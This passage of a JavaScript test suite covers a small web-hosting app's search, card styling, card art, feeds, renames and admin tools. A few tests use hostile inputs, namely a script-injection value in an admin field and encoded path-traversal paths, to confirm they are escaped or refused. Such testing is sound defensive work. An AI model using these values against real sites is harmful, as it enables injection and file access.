  assert.doesNotMatch(res.text, /over your/);
  assert.ok(fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'roomy', 'e.txt')));
});

test('restarting with a higher QUOTA_MB raises existing members; a lower one leaves them', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'puppypad-quota-'));
  // each run is a fresh process on the same database, like a restart after editing .env
  const start = (quota) => Number(require('child_process').execFileSync(process.execPath, ['-e', `
    const { db } = require('./src/db');
    db.prepare("INSERT OR IGNORE INTO users (username, email, pw_hash, signup_ip, created_at, updated_at) VALUES ('old', 'o@x', 'h', '1', 0, 0)").run();
    require('./src/server');
    process.stdout.write(String(db.prepare('SELECT quota_mb FROM users').get().quota_mb));
    process.exit(0);`], { cwd: path.join(__dirname, '..'), env: { ...process.env, DATA_DIR: dir, QUOTA_MB: String(quota) } }));
  assert.equal(start(50), 50);
  assert.equal(start(500), 500);
  assert.equal(start(100), 500);
});

test('members tag their site, and the dog park finds sites by name or tag', async () => {
  const m = await member('tagdog');
  makeListed('tagdog');
  await req('post', '/dashboard/tags').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, tags: 'Pixel-Art, cats #cats <b> retro x y z' });
  assert.equal(db.prepare('SELECT tags FROM users WHERE username = ?').get('tagdog').tags, 'pixel-art cats retro x y');
  assert.match((await req('get', '/site/tagdog')).text, /href="\/browse\?q=pixel-art">#pixel-art</);
  const search = async (q) => (await req('get', `/browse?q=${encodeURIComponent(q)}`)).text;
  assert.match(await search('pixel'), /\/site\/tagdog/);
  assert.match(await search('TAGD'), /\/site\/tagdog/);
  const none = await search('nomatch%_');
  assert.doesNotMatch(none, /\/site\/tagdog/);
  assert.match(none, /No sites match/);
  assert.match(none, /name="robots" content="noindex"/);
  assert.match(await search('cats'), /sort=newest&amp;q=cats/); // sort links keep the search
  // hidden sites stay out of search too
  db.prepare('UPDATE users SET hidden = 1 WHERE username = ?').run('tagdog');
  assert.doesNotMatch(await search('pixel'), /\/site\/tagdog/);
});

test('every /browse card carries the six Card parts, with or without a screenshot', async () => {
  for (const name of ['partshot', 'partnone']) {
    const m = await member(name);
    await upload(m, 'index.html', '<h1>parts</h1>');
    db.prepare("UPDATE users SET created_at = ?, tagline = 'hi', tags = 'parts' WHERE username = ?").run(Date.now() - 25 * 3600000, name);
  }
  db.prepare('UPDATE users SET shot_dirty = 1 WHERE username = ?').run('partshot');
  const jpg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(200, 7)]);
  assert.equal((await req('post', '/internal/shots/partshot').set('x-shot-token', 'test-shot-token').set('Content-Type', 'application/octet-stream').send(jpg)).status, 204);
  // a bare site with no tagline and no tags still gets every hook
  const bare = await member('partbare');
  await upload(bare, 'index.html', '<h1>bare</h1>');
  makeListed('partbare');
  const page = (await req('get', '/browse?q=part')).text;
  assert.match(page, /<div data-part="tagline" class="t"><\/div><div data-part="tags" class="t"><\/div>/);
  for (const name of ['partshot', 'partnone', 'partbare']) {
    const { id } = db.prepare('SELECT id FROM users WHERE username = ?').get(name);
    // the scope class sits on the outer card, so the scoped selector `.cs-<id> [data-part=card]` reaches the inner root
    const card = page.match(new RegExp(`<li class="card cs-${id}[^"]*"><div data-part="card">[^]*?/site/${name}[^]*?</li>`));
    assert.ok(card, `${name} has an outer card keyed by its id around the inner card root`);
    for (const part of ['shot', 'name', 'tagline', 'tags', 'stats']) assert.match(card[0], new RegExp(`data-part="${part}"`), `${name} has ${part}`);
    assert.match(card[0], new RegExp(`<a data-part="name" href="[^"]*${name}[^"]*"><b>`));
  }
  assert.match(page, /<a data-part="shot" href="[^"]*"><img class="shot"/);
  assert.match(page, /<a data-part="shot" class="shot none"/);
  // other card surfaces keep the stock markup
  assert.doesNotMatch((await req('get', '/')).text, /data-part/);
});

// a member whose site is old and edited, so its card shows on /browse
async function listedMember(name) {
  const m = await member(name);
  await upload(m, 'index.html', '<h1>card</h1>');
  makeListed(name);
  m.id = db.prepare('SELECT id FROM users WHERE username = ?').get(name).id;
  return m;
}
const saveCard = (m, css) => req('post', '/dashboard/card').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, css });
// the member <style> on /browse, or null when the page sends none
const memberCss = async (q) => (await req('get', `/browse?q=${q}`)).text.match(/<head>[^]*<\/head>/)[0].match(/<style>([^]*?)<\/style>/)?.[1] ?? null;

test('a card style saved on /dashboard/card shows on /browse, scoped to that card', async () => {
  const m = await listedMember('cardsave');
  assert.equal(await memberCss('cardsave'), null);
  const dash = (await req('get', '/dashboard').set('Cookie', m.cookie)).text;
  assert.match(dash, /href="\/dashboard\/card"/);

  const css = '[data-part=card] { transform: rotate(2deg) }';
  const res = await saveCard(m, css);
  assert.equal(res.status, 302);
  assert.match(res.headers.location, /^\/dashboard\/card\?ok=/);
  assert.equal(await memberCss('cardsave'), `.cs-${m.id} [data-part=card]{transform:rotate(2deg)}`);
  // the page shows the source exactly as typed
  assert.match((await req('get', '/dashboard/card').set('Cookie', m.cookie)).text, /<textarea[^>]*>\[data-part=card\] \{ transform: rotate\(2deg\) \}<\/textarea>/);
  // the inline style comes after site.css, and /browse is never cached
  const page = await req('get', '/browse?q=cardsave');
  assert.match(page.text, /<link rel="stylesheet" href="\/site\.css[^"]*">[^]*<style>/);
  assert.doesNotMatch(page.headers['cache-control'] || '', /public|max-age=[1-9]/);
  assert.match(page.headers['cache-control'], /no-store/);
});

test('a rejected card style save keeps the typed text and the old style; an empty save is the stock card again', async () => {
  const m = await listedMember('cardreject');
  const stock = (await req('get', '/browse?q=cardreject')).text;
  await saveCard(m, '[data-part=name] { color: red }');
  const live = await memberCss('cardreject');

  const bad = await saveCard(m, '.foo { color: <b>blue</b> }');
  assert.equal(bad.status, 400); // the page again, no redirect
  assert.match(bad.text, /<p class="err" role="alert">Not saved: [^<]*<\/p>[^]*<textarea[^>]*>\.foo \{ color: &lt;b&gt;blue&lt;\/b&gt; \}<\/textarea>/);
  assert.equal(await memberCss('cardreject'), live);

  assert.match((await saveCard(m, '  \n')).headers.location, /^\/dashboard\/card\?ok=/);
  assert.match((await req('get', '/dashboard/card').set('Cookie', m.cookie)).text, /<textarea[^>]*><\/textarea>/);
  assert.equal((await req('get', '/browse?q=cardreject')).text.replace(/_csrf" value="[^"]*"/g, ''), stock.replace(/_csrf" value="[^"]*"/g, ''));
});

test('a saved card style the sanitizer now rejects says so on the dashboard until fixed', async () => {
  const ok = await listedMember('cardstale');
  const bad = await listedMember('cardnowbad');
  await saveCard(ok, '[data-part=card] { color: red }');
  // as the startup rebuild leaves a source the current sanitizer rejects
  db.prepare("INSERT INTO card_styles (user_id, source, error, version, updated_at) VALUES (?, '[data-part=card] { position: fixed }', 'Position can only be static, relative or absolute.', ?, 0)").run(bad.id, require('../src/cardstyle').VERSION);
  assert.equal(await memberCss('cardnowbad'), null);
  const page = (await req('get', '/dashboard/card').set('Cookie', bad.cookie)).text;
  assert.match(page, /<p class="err" role="alert">[^<]*stock card: Position[^<]*<\/p>[^]*<textarea[^>]*>\[data-part=card\] \{ position: fixed \}<\/textarea>/);
  const line = /<p class="err">Your card style no longer passes our checks, so your card shows the stock card\. <a href="\/dashboard\/card">Fix it\.<\/a><\/p>/g;
  assert.equal((await req('get', '/dashboard').set('Cookie', bad.cookie)).text.match(line)?.length, 1);
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', ok.cookie)).text, line);
  assert.doesNotMatch((await req('get', '/dashboard/card').set('Cookie', ok.cookie)).text, /class="err"/);

  await saveCard(bad, '[data-part=card] { color: green }');
  assert.doesNotMatch((await req('get', '/dashboard/card').set('Cookie', bad.cookie)).text, /class="err"/);
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', bad.cookie)).text, line);
  assert.equal(await memberCss('cardnowbad'), `.cs-${bad.id} [data-part=card]{color:green}`);
});

test('card style goes with its Site or Login, and only the current Site\'s owner can save it', async () => {
  const a = await listedMember('cardowner');
  const b = await listedMember('cardother');
  // the form saves for the current Site only; nothing in it names another
  await req('post', '/dashboard/card').set('Cookie', b.cookie).type('form').send({ _csrf: b.csrf, css: '[data-part=card] { color: red }', site: 'cardowner', user_id: a.id });
  assert.equal(await memberCss('cardowner'), null);
  assert.match(await memberCss('cardother'), new RegExp(`^\\.cs-${b.id} `));
  // someone else's session token can't save it
  assert.equal((await req('post', '/dashboard/card').set('Cookie', a.cookie).type('form').send({ _csrf: b.csrf, css: '[data-part=card] { color: blue }' })).status, 403);
  assert.equal((await req('post', '/dashboard/card').type('form').send({ css: '[data-part=card] { color: blue }' })).headers.location, '/login');

  // a banned Site can't open or post the page, and its link is hidden
  db.prepare('UPDATE users SET banned = 1 WHERE id = ?').run(b.id);
  assert.equal((await req('get', '/dashboard/card').set('Cookie', b.cookie)).headers.location, '/dashboard');
  assert.equal((await saveCard(b, '[data-part=card] { color: blue }')).headers.location, '/dashboard');
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', b.cookie)).text, /\/dashboard\/card/);

  // deleting the Site (here, its Login) deletes the row
  await saveCard(a, '[data-part=card] { color: red }');
  const count = (id) => db.prepare('SELECT COUNT(*) n FROM card_styles WHERE user_id = ?').get(id).n;
  assert.equal(count(a.id), 1);
  await req('post', '/dashboard/delete-account').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, password: 'longpassword1' });
  assert.equal(db.prepare('SELECT COUNT(*) n FROM users WHERE id = ?').get(a.id).n, 0);
  assert.equal(count(a.id), 0);
  db.prepare('DELETE FROM users WHERE id = ?').run(b.id);
  assert.equal(count(b.id), 0);
});

// card art goes straight onto disk, as any route that writes Site files would leave it
const { siteDir } = require('../src/sitefiles');
const PNG = (n = 100) => Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), Buffer.alloc(n - 8, 1)]);
const GIF = Buffer.concat([Buffer.from('GIF89a'), Buffer.alloc(40, 2)]);
const artFile = (site, rel, data) => {
  const full = path.join(siteDir(site), rel);
  fs.rmSync(full, { recursive: true, force: true });
  fs.mkdirSync(path.dirname(full), { recursive: true });
  if (data === 'folder') fs.mkdirSync(full); else if (data) fs.writeFileSync(full, data);
  return full;
};
const vOf = (full) => { const s = fs.statSync(full); return `${Math.floor(s.mtimeMs)}-${s.size}`; };

test('card art: /card-art serves a listed Site\'s art as a sandboxed image, cached, outside bandwidth', async () => {
  const m = await listedMember('artpad');
  await saveCard(m, '[data-part=card] { background: url("art/it\'s here.png") } [data-part=name]::after { content: ""; background: image-set("b.gif" 1x) }');
  assert.equal((await req('get', '/card-art/artpad/b.gif')).status, 404);
  const png = artFile('artpad', "art/it's here.png", PNG());
  artFile('artpad', 'b.gif', GIF);
  const url = `/card-art/artpad/art/it's%20here.png?v=${vOf(png)}`;
  assert.match(await memberCss('artpad'), new RegExp(`url\\("${url.replace(/[?.]/g, '\\$&')}"\\)`));

  const bw = () => db.prepare('SELECT bw_bytes FROM users WHERE id = ?').get(m.id).bw_bytes;
  const before = bw();
  const art = await req('get', url).buffer(true);
  assert.equal(art.status, 200);
  assert.deepEqual(art.body, PNG());
  assert.equal(art.headers['content-type'], 'image/png');
  assert.equal(art.headers['content-security-policy'], 'sandbox');
  assert.equal(art.headers['x-content-type-options'], 'nosniff');
  assert.equal(art.headers['cache-control'], 'public, max-age=86400');
  assert.equal((await req('get', '/card-art/artpad/b.gif')).headers['content-type'], 'image/gif');
  assert.equal(bw(), before); // card art doesn't count toward bandwidth
  // hotlinked or not, the hotlink limiter doesn't apply
  for (let i = 0; i < 70; i++) assert.equal((await req('get', url).set('Referer', 'https://elsewhere.example/')).status, 200);

  // a failing file is a 404 that is still sandboxed
  artFile('artpad', "art/it's here.png", Buffer.from('not a png at all, really'));
  const r = await req('get', url);
  assert.equal(r.status, 404);
  assert.equal(r.headers['content-security-policy'], 'sandbox');
  assert.equal(r.headers['x-content-type-options'], 'nosniff');
  artFile('artpad', "art/it's here.png", PNG());

  // 404 for a file the style doesn't use, encoded traversal, and Sites /browse leaves out
  artFile('artpad', 'other.png', PNG());
  for (const p of ['other.png', '%2e%2e/artpad/b.gif', 'art/%2e%2e/b.gif', 'art/..%2fb.gif']) assert.equal((await req('get', `/card-art/artpad/${p}`)).status, 404, p);
  assert.equal((await req('get', url)).status, 200);
  for (const [col, val] of [['hidden', 1], ['banned', 1], ['verified', 0], ['updates', 0]]) {
    db.prepare(`UPDATE users SET ${col} = ? WHERE id = ?`).run(val, m.id);
    assert.equal((await req('get', url)).status, 404, col);
    db.prepare(`UPDATE users SET ${col} = ? WHERE id = ?`).run(val ? 0 : 1, m.id);
  }
  assert.equal((await req('get', url)).status, 200);
});

// one side of a page: the card with this scope class and the member <style> in the head, or null for each
const cardSide = (html, id) => ({ li: html.match(new RegExp(`<li class="card cs-${id}[ "][^]*?</li>`))?.[0] ?? null, css: html.match(/<head>[^]*<\/head>/)[0].match(/<style>([^]*?)<\/style>/)?.[1] ?? null });

test('/dashboard/card shows the saved card as /browse does, next to the stock card, and says why', async () => {
  const m = await listedMember('cardcheck');
  const page = async () => (await req('get', '/dashboard/card').set('Cookie', m.cookie)).text.replace(/&#39;/g, "'");
  const browse = async () => cardSide((await req('get', '/browse?q=cardcheck')).text, m.id);
  let p = await page();
  assert.match(p, /Your card shows the stock card because: you haven't saved a card style\./);
  // the reference: all six parts and the rules
  for (const part of ['card', 'shot', 'name', 'tagline', 'tags', 'stats']) assert.ok(p.includes(`<code>[data-part="${part}"]</code>`), part);
  for (const rule of ['4 KB', 'at most 8 art files', 'PNG, JPEG, GIF, WebP or AVIF', '<code>position: fixed</code>', '<code>sticky</code>', '<code>@keyframes</code>']) assert.ok(p.includes(rule), rule);
  assert.doesNotMatch(p, /isn't in the dog park/);

  await saveCard(m, '[data-part=card] { transform: rotate(2deg) }');
  p = await page();
  assert.match(p, /Your card shows your style\./);
  assert.doesNotMatch(p, /because:/);
  assert.ok(cardSide(p, m.id).css);
  assert.deepEqual(cardSide(p, m.id), await browse());
  // beside it, the stock card: the same card without the scope class, so no member CSS reaches it
  const all = p.match(/<li class="card[ "][^]*?<\/li>/g);
  assert.equal(all.length, 2);
  assert.doesNotMatch(all[1], /cs-\d/);
  assert.equal(all[1].replace(/<li class="[^"]*">/, ''), all[0].replace(/<li class="[^"]*">/, ''));

  // failing art saves; the result and the page list only the failing files, with reasons
  artFile('cardcheck', 'ok.png', PNG());
  const res = await saveCard(m, '[data-part=card] { background: url(ok.png), url(gone.gif) }');
  assert.equal(decodeURIComponent(res.headers.location), '/dashboard/card?ok=Saved your card style.');
  p = await page();
  assert.match(p, /Your card shows the stock card because: some of its art files don't work\./);
  assert.match(p, /<li><code>gone\.gif<\/code>: missing<\/li>/);
  assert.doesNotMatch(p, /<code>ok\.png<\/code>:/);
  assert.equal(cardSide(p, m.id).css, null);
  assert.deepEqual(cardSide(p, m.id), await browse());

  // a hidden Site sees the note and can still save
  await req('post', '/dashboard/hidden').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, hidden: '1' });
  assert.match((await saveCard(m, '[data-part=name] { color: red }')).headers.location, /^\/dashboard\/card\?ok=/);
  p = await page();
  assert.match(p, /Your site isn't in the dog park right now, so nobody sees this card yet\./);
  assert.match(p, /Your card shows your style\./);
  assert.match(cardSide(p, m.id).css, /color:red/);
});

test('card art: a hidden or new Site sees its own art in the /dashboard/card preview; nobody else does', async () => {
  const m = await listedMember('arthide');
  const other = await member('artpeek');
  const png = artFile('arthide', 'pup.png', PNG());
  await saveCard(m, '[data-part=card] { background: url(pup.png) }');
  const url = `/card-art/arthide/pup.png?v=${vOf(png)}`;
  await req('post', '/dashboard/hidden').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, hidden: '1' });
  for (const setup of [() => {}, () => db.prepare('UPDATE users SET hidden = 0, created_at = ? WHERE id = ?').run(Date.now(), m.id)]) {
    setup();
    assert.ok((await req('get', '/dashboard/card').set('Cookie', m.cookie)).text.includes(url.replace(/'/g, '&#39;')));
    assert.equal((await req('get', url)).status, 404);
    assert.equal((await req('get', url).set('Cookie', other.cookie)).status, 404);
    const own = await req('get', url).set('Cookie', m.cookie).buffer(true);
    assert.equal(own.status, 200);
    assert.deepEqual(own.body, PNG());
    assert.equal(own.headers['cache-control'], 'private, no-store'); // never cached for others while the Site is unlisted
    assert.equal(own.headers['content-security-policy'], 'sandbox');
  }
  // a taken-down Site's own session doesn't see it either
  db.prepare('UPDATE users SET banned = 1 WHERE id = ?').run(m.id);
  assert.equal((await req('get', url).set('Cookie', m.cookie)).status, 404);
});

test('feed updates name the files they changed, folded into one event per hour', async () => {
  const a = await member('filedog');
  const f = await member('filefan');
  await req('post', '/follow').set('Cookie', f.cookie).type('form').send({ _csrf: f.csrf, site: 'filedog' });
  await upload(a, 'kitty.png', 'png');
  await req('post', '/dashboard/save').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, path: 'about.html', content: 'hi' });
  for (const n of ['a', 'b', 'c', 'd']) await upload(a, `${n}.txt`, n);
  const events = db.prepare("SELECT files FROM events WHERE user_id = (SELECT id FROM users WHERE username = 'filedog') AND kind = 'update'").all();
  assert.equal(events.length, 1);
  assert.equal(events[0].files, 'd.txt\nc.txt\nb.txt\na.txt\nabout.html\nkitty.png');
  const feed = (await req('get', '/feed').set('Cookie', f.cookie)).text;
  assert.match(feed, /updated <a href="http:\/\/filedog\.pad\.test\/d\.txt">d\.txt<\/a>, .*about\.html<\/a> and 1 more/);
  assert.match((await req('get', '/site/filedog')).text, /href="http:\/\/filedog\.pad\.test\/about\.html"/);
});

test('Atom feeds: one per site, and recently updated without hidden or new sites', async () => {
  const a = await member('atomdog');
  await req('post', '/dashboard/save').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, path: 'index.html', content: 'hi' });
  const site = await req('get', '/site/atomdog/feed.xml');
  assert.equal(site.status, 200);
  assert.match(site.headers['content-type'], /application\/atom\+xml/);
  assert.match(site.text, /<title>atomdog updated index\.html<\/title>/);
  assert.match(site.text, /<title>atomdog joined<\/title>/);
  assert.match(site.text, /&lt;a href=&quot;http:\/\/atomdog\.pad\.test\/index\.html&quot;&gt;/);
  assert.match((await req('get', '/site/atomdog')).text, /rel="alternate" type="application\/atom\+xml"[^>]*href="\/site\/atomdog\/feed\.xml"/);
  assert.equal((await req('get', '/site/nobody-here/feed.xml')).status, 404);
  // brand new: not in the global feed yet
  assert.doesNotMatch((await req('get', '/feed.xml')).text, /atomdog/);
  makeListed('atomdog');
  const global = (await req('get', '/feed.xml')).text;
  assert.match(global, /<title>atomdog updated index\.html<\/title>/);
  assert.doesNotMatch(global, /atomdog joined/);
  db.prepare('UPDATE users SET hidden = 1 WHERE username = ?').run('atomdog');
  assert.doesNotMatch((await req('get', '/feed.xml')).text, /atomdog/);
  assert.equal((await req('get', '/site/atomdog/feed.xml')).headers['x-robots-tag'], 'noindex');
});

// the cases live in test/sitefiles.test.js; this shows the page lists them
test('the link checker lists links and images that point at missing files of the site', async () => {
  const m = await member('linkcheck');
  await upload(m, 'about.html', '<p>about</p>');
  await upload(m, 'index.html', '<a href="/about">clean</a> <img src=\'gone.png\'> <a href="/nope/">dir</a>');
  const res = await req('get', '/dashboard/links').set('Cookie', m.cookie);
  assert.equal(res.status, 200);
  const listed = [...res.text.matchAll(/<code>([^<]*)<\/code>/g)].map((x) => x[1]);
  assert.deepEqual(listed, ['gone.png', '/nope/']);
  await upload(m, 'index.html', '<a href="&#97;bout.html">ok</a><plaintext><img src="gone.png"></plaintext>');
  assert.match((await req('get', '/dashboard/links').set('Cookie', m.cookie)).text, /No broken links/);
});

test('the editor offers the site images to insert into a page, and the uploader offers to shrink photos', async () => {
  const m = await member('imgpick');
  await upload(m, 'cat.png', 'png');
  await upload(m, 'notes.txt', 'hi');
  const page = await req('get', '/dashboard/edit?path=index.html').set('Cookie', m.cookie);
  assert.match(page.text, /<select id="imgpick">.*<option>cat\.png<\/option>/);
  assert.doesNotMatch(page.text, /<option>notes\.txt/);
  assert.doesNotMatch((await req('get', '/dashboard/edit?path=notes.txt').set('Cookie', m.cookie)).text, /id="imgpick"/);
  const dash = (await req('get', '/dashboard').set('Cookie', m.cookie)).text;
  assert.match(dash, /id="shrink"/);
  // the page scripts at least parse
  for (const s of [...page.text.matchAll(/<script[^>]*>([^]*?)<\/script>/g), ...dash.matchAll(/<script[^>]*>([^]*?)<\/script>/g)]) new Function(s[1]); // eslint-disable-line no-new-func
});

test('visitor stats count page views and referring sites per day without cookies, for 30 days', async () => {
  const m = await member('stats-pad');
  await upload(m, 'about.html', '<p>about</p>');
  await upload(m, 'cat.png', 'png');
  const host = 'stats-pad.pad.test';
  await req('get', '/', host).set('Referer', 'https://friend.example/links');
  await req('get', '/about', host).set('Referer', 'http://stats-pad.pad.test/');
  await req('get', '/about', host);
  await req('get', '/cat.png', host).set('Referer', 'https://friend.example/');
  await req('get', '/missing.html', host);
  await req('get', '/', host).set('User-Agent', 'Googlebot/2.1');
  const res = await req('get', '/dashboard/stats').set('Cookie', m.cookie);
  assert.equal(res.status, 200);
  const id = db.prepare('SELECT id FROM users WHERE username = ?').get('stats-pad').id;
  assert.deepEqual(db.prepare('SELECT path, views FROM page_views WHERE user_id = ? ORDER BY path').all(id), [{ path: '/', views: 1 }, { path: '/about', views: 2 }]);
  assert.deepEqual(db.prepare('SELECT host, views FROM referrers WHERE user_id = ?').all(id), [{ host: 'friend.example', views: 1 }]);
  assert.match(res.text, /friend\.example/);
  db.prepare("UPDATE page_views SET day = '2000-01-01' WHERE user_id = ? AND path = '/'").run(id);
  app.housekeeping();
  assert.equal(db.prepare('SELECT COUNT(*) n FROM page_views WHERE user_id = ?').get(id).n, 1);
});

test('a member renames their site: everything follows, the old name redirects and is held, and renames wait RENAME_DAYS', async () => {
  const m = await member('old-name');
  await upload(m, 'about.html', '<p>about</p>');
  const id = db.prepare('SELECT id FROM users WHERE username = ?').get('old-name').id;
  const fan = await member('rename-fan');
  await req('post', '/follow').set('Cookie', fan.cookie).type('form').send({ _csrf: fan.csrf, site: 'old-name' });
  const rename = (username, password = 'longpassword1') => req('post', '/dashboard/rename').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, username, password });

  assert.match((await rename('new-name', 'wrongpassword')).text, /Wrong password/);
  assert.match((await rename('rename-fan')).text, /That site name is taken/);
  assert.match((await rename('admin')).text, /not available/);
  const ok = await rename('new-name');
  assert.equal(ok.status, 302);
  assert.equal(db.prepare('SELECT username FROM users WHERE id = ?').get(id).username, 'new-name');
  assert.equal((await req('get', '/about', 'new-name.pad.test')).status, 200);
  assert.equal(db.prepare('SELECT COUNT(*) n FROM follows WHERE followed_id = ?').get(id).n, 1);

  const old = await req('get', '/about?x=1', 'old-name.pad.test');
  assert.equal(old.status, 301);
  assert.equal(old.headers.location, 'http://new-name.pad.test/about?x=1');
  assert.equal((await req('get', '/site/old-name')).headers.location, '/site/new-name');
  assert.equal((await req('get', '/site/old-name/feed.xml')).headers.location, '/site/new-name/feed.xml');
  assert.match((await signup('old-name', 'squatter@example.com')).text, /That site name is taken/);

  // too soon for another rename, but once the wait is over the member may take their old name back
  assert.match((await rename('third-name')).text, /rename your site again in 30 days/);
  db.prepare('UPDATE users SET renamed_at = 0 WHERE id = ?').run(id);
  assert.equal((await rename('old-name')).status, 302);
  assert.equal((await req('get', '/about', 'old-name.pad.test')).status, 200);
  assert.equal((await req('get', '/', 'new-name.pad.test')).headers.location, 'http://old-name.pad.test/');

  // once the site is gone, its old names stop redirecting
  db.prepare('DELETE FROM users WHERE id = ?').run(id);
  assert.equal((await req('get', '/', 'new-name.pad.test')).status, 404);
});

test('uploads can shrink big photos on the server, keeping name and type and dropping camera details', async () => {
  const sharp = require('sharp');
  const m = await member('shrinker');
  const photo = await sharp({ create: { width: 2400, height: 1200, channels: 3, background: '#3a6' } }).jpeg({ quality: 100 }).withMetadata({ exif: { IFD0: { Make: 'PupCam' } } }).toBuffer();
  const send = (name, data, shrink) => {
    const r = req('post', '/dashboard/upload').set('Cookie', m.cookie).field('_csrf', m.csrf).field('dir', '');
    if (shrink) r.field('shrink', '1');
    return r.attach('files', data, name);
  };
  await send('big.jpg', photo, true);
  await send('kept.jpg', photo, false);
  await send('broken.jpg', Buffer.from('not really a jpeg'), true);
  const dir = path.join(process.env.DATA_DIR, 'sites', 'shrinker');
  const big = await sharp(path.join(dir, 'big.jpg')).metadata();
  assert.deepEqual([big.format, big.width, big.height, big.exif], ['jpeg', 1600, 800, undefined]);
  assert.ok(fs.statSync(path.join(dir, 'big.jpg')).size < photo.length);
  assert.equal((await sharp(path.join(dir, 'kept.jpg')).metadata()).width, 2400);
  assert.equal(fs.readFileSync(path.join(dir, 'broken.jpg'), 'utf8'), 'not really a jpeg');
  // the stored disk total matches what is really there
  const onDisk = U.dirSize(dir).total;
  assert.ok((await req('get', '/dashboard').set('Cookie', m.cookie)).text.includes(U.fmtBytes(onDisk)));
});

const bossLogin = async () => {
  const cookie = (await req('post', '/login').type('form').send({ username: 'boss@example.com', password: 'longpassword1' })).headers['set-cookie'][0].split(';')[0];
  return { cookie, csrf: (await req('get', '/admin').set('Cookie', cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1] };
};
const post = (m, url, body) => req('post', url).set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...body });
const eventOf = (name) => db.prepare('SELECT e.id FROM events e JOIN users u ON u.id = e.user_id WHERE u.username = ? ORDER BY e.id DESC').get(name).id;

test('"act" on /admin fills every site box with that name, escaped', async () => {
  const boss = await bossLogin();
  const page = (await req('get', '/admin?site=picked').set('Cookie', boss.cookie)).text;
  for (const id of ['bsite', 'ssite', 'fsite', 'csite']) assert.match(page, new RegExp(`id="${id}" name="site" value="picked"`), id);
  assert.match(page, /Acting on <b>picked<\/b>/);
  const evil = (await req('get', `/admin?site=${encodeURIComponent('"><script>x</script>')}`).set('Cookie', boss.cookie)).text;
  assert.ok(!evil.includes('<script>x'));
  assert.match(evil, /value="&quot;&gt;&lt;script&gt;x&lt;\/script&gt;"/);
});

test('staff picks and the site of the week are set from /admin and shown on the home page while listed', async () => {
  const boss = await bossLogin();
  const m = await member('picked');
  await upload(m, 'index.html', '<h1>pick me</h1>');
  await member('weekly');
  makeListed('picked', 'weekly');
  await post(boss, '/admin/feature', { site: 'picked', action: 'pick' });
  await post(boss, '/admin/feature', { site: 'weekly', action: 'sotw' });
  for (const action of [undefined, '', 'constructor', ['sotw', 'unpick']]) {
    assert.equal((await post(boss, '/admin/feature', { site: 'picked', action })).status, 204);
  }
  let home = (await req('get', '/')).text;
  assert.match(home, /Site of the week<\/h2><div class="sotw">[^]*?weekly/);
  assert.match(home, /Staff picks<\/h2><ul class="grid"><li class="card">[^]*?picked/);
  assert.match((await req('get', '/admin').set('Cookie', boss.cookie)).text, /Site of the week: <a href="\/site\/weekly">/);
  // one site of the week at a time
  await post(boss, '/admin/feature', { site: 'picked', action: 'sotw' });
  assert.deepEqual(db.prepare('SELECT username FROM users WHERE sotw_at > 0').all().map((r) => r.username), ['picked']);
  // hidden sites stay off the home page; unpicking and clearing take them off
  db.prepare("UPDATE users SET hidden = 1 WHERE username = 'picked'").run();
  assert.doesNotMatch((await req('get', '/')).text, /Site of the week|Staff picks/);
  db.prepare("UPDATE users SET hidden = 0 WHERE username = 'picked'").run();
  // a taken-down site can still lose its pick
  db.prepare("UPDATE users SET banned = 1 WHERE username = 'picked'").run();
  await post(boss, '/admin/feature', { site: 'picked', action: 'unpick' });
  db.prepare("UPDATE users SET banned = 0 WHERE username = 'picked'").run();
  assert.equal(db.prepare("SELECT staff_pick FROM users WHERE username = 'picked'").get().staff_pick, 0);
  await post(boss, '/admin/feature', { action: 'unsotw' });
  assert.ok(db.prepare("SELECT 1 FROM admin_log WHERE action = 'clear site of the week' AND site = 'picked'").get());
  home = (await req('get', '/')).text;
  assert.doesNotMatch(home, /Site of the week|Staff picks/);
  assert.deepEqual(db.prepare("SELECT action FROM admin_log WHERE action IN ('staff pick', 'site of the week', 'remove staff pick') AND site = 'picked' ORDER BY id").all().map((r) => r.action), ['staff pick', 'site of the week', 'remove staff pick']);
  // members can't do it
  assert.equal((await post(m, '/admin/feature', { site: 'picked', action: 'pick' })).status, 404);
});

// one admin login for the card clearing tests, so they don't use up the login rate limit later tests need
let cardBossLogin;
const cardBoss = () => (cardBossLogin ??= bossLogin());

test('an admin clears a card style from /admin: the stock card again, one log row with the reason', async () => {
  const boss = await cardBoss();
  const m = await listedMember('cardclear');
  await saveCard(m, '[data-part=card] { transform: rotate(9deg) }');
  assert.ok(await memberCss('cardclear'));
  assert.match((await req('get', '/admin?site=cardclear').set('Cookie', boss.cookie)).text, /<summary>Card style<\/summary>[^]*action="\/admin\/card-clear"[^]*id="csite" name="site" value="cardclear"[^]*<button>Clear card style<\/button>/);

  const res = await post(boss, '/admin/card-clear', { site: 'cardclear', reason: `  ${'r'.repeat(250)}` });
  assert.match(res.text, /<p class="ok" role="status">Cleared the card style of cardclear\.<\/p>/);
  assert.equal(await memberCss('cardclear'), null);
  assert.equal((await req('get', '/dashboard/card').set('Cookie', m.cookie)).text.match(/<textarea[^>]*>([^<]*)</)[1], '');
  const rows = db.prepare("SELECT admin, action, detail FROM admin_log WHERE site = 'cardclear'").all();
  assert.deepEqual(rows, [{ admin: 'boss', action: 'clear card style', detail: 'r'.repeat(200) }]);
});

test('the member sees why their card style was cleared until their next passing save', async () => {
  const boss = await cardBoss();
  const m = await listedMember('cardnoted');
  await saveCard(m, '[data-part=card] { color: red }');
  await post(boss, '/admin/card-clear', { site: 'cardnoted', reason: 'rude <words>' });
  const notice = 'An admin removed your card style: rude &lt;words&gt;';
  assert.ok((await req('get', '/dashboard/card').set('Cookie', m.cookie)).text.includes(notice));
